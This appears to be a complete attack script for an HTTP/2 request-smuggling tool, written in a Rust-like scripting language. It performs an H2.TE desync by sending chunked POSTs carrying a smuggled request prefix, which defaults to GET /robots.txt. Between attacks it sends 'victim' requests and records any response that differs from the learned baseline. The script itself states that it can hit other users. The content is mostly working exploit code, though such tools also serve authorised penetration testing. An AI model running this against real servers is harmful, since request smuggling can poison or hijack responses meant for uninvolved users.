// H2.TE request smuggling (HTTP Request Smuggler H2-TE): target.req is a chunked POST with the body 0\r\n\r\n and a transfer-encoding: chunked header (or one injected with ^~), no %s; sent kettled over HTTP/2. 5 rounds of target.req plus a smuggled prefix (base_input, default GET /robots.txt) then 4 plain copies; keeps responses unlike 3 baseline copies. Can hit other users.
fn queue_requests(target, wordlists) {
    let engine = request_engine(#{ endpoint: target.endpoint, engine: "http2", concurrent_connections: 5, max_retries_per_request: 0 });
    let prefix = if target.base_input == "" { "GET /robots.txt HTTP/1.1\r\nX-Ignore: X" } else { target.base_input };
    if !prefix.contains("\r") { prefix.replace("\n", "\r\n"); }
    engine.set_state("learnt", 0);
    for i in 0..3 { engine.queue(target.req, (), #{ learn: 1, label: "baseline", kettled: true }); }
    while engine.state("learnt") < 3 { sleep(50); }
    for turn in 0..5 {
        // Kettled keeps transfer-encoding; a Content-Length header, if any, is fixed to cover the prefix.
        engine.queue(target.req + prefix, (), #{ label: "attack", kettled: true });
        for i in 0..4 {
            engine.queue(target.req, (), #{ label: "victim", kettled: true });
            sleep(50);
        }
        sleep(1000);
    }
}
fn handle_response(req, interesting) {
    if req.label == "baseline" {
        let engine = req.engine;
        engine.set_state("learnt", engine.state("learnt") + 1);
    } else if interesting {
        table.add(req);
    }
}
